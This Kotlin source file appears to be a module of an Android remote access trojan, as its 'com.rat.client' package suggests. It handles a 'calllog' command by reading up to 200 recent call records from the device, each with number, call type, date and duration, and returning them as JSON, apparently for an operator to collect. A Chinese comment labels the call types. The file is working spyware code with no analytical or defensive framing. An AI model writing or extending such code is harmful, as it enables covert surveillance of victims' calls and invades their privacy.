package com.rat.client.module

import android.content.Context
import android.provider.CallLog
import org.json.JSONArray
import org.json.JSONObject

class CallLogModule(private val ctx: Context) : Module {
    override fun commands() = listOf("calllog")
    override suspend fun handle(cmd: String, args: JSONObject): JSONObject {
        val out = JSONArray()
        ctx.contentResolver.query(CallLog.Calls.CONTENT_URI,
            arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE,
                CallLog.Calls.DATE, CallLog.Calls.DURATION),
            null, null, "${CallLog.Calls.DATE} DESC LIMIT 200")?.use { c ->
            while (c.moveToNext()) {
                out.put(JSONObject()
                    .put("num", c.getString(0))
                    .put("type", c.getInt(1))     // 1来电 2去电 3未接
                    .put("date", c.getLong(2))
                    .put("dur", c.getLong(3)))
            }
        }
        return JSONObject().put("ok", true).put("data", out)
    }
}
